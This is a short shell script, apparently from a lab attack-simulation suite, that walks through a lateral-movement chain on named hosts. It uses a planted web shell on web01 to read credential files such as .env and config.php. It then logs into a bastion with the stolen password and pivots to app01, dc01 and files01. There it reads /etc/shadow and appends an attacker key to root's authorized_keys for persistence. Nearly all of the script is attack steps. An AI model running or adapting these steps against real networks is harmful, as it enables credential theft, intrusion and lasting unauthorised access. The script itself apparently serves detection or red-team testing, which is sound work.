#!/bin/sh
# The showcase pivot: web shell on web01, steal credentials, jump to the bastion, then fan out across
# the internal network to the app server, the domain controller and the file server (T1505.003 -> T1021.004).
STEP_TOTAL=4; . /lab/attacks/lib.sh
use_ip
shell=$(pick 1 uploads/cmd.php uploads/up.php)
step "Reading credentials through the web shell on web01"
for c in whoami "cat+/var/www/.env" "cat+config.php"; do hit "/$shell?cmd=$c"; nap; done
step "Using the stolen password to log in to the bastion"
break_in bastion "id"
step "Pivoting from the bastion into the corporate network"
hop app01 "hostname; id"
hop dc01 "hostname; id"
hop files01 "hostname; id"
step "Grabbing a prize on each server"
hop app01 "sudo /usr/bin/cat /etc/shadow > /dev/null"
hop dc01 "sudo /usr/bin/cat /etc/shadow > /dev/null"
hop files01 "sudo /bin/sh -c 'echo attacker-key >> /root/.ssh/authorized_keys'"
say "attacker now has access across web01 -> bastion -> app01/dc01/files01"
done_attack "lateral movement finished"
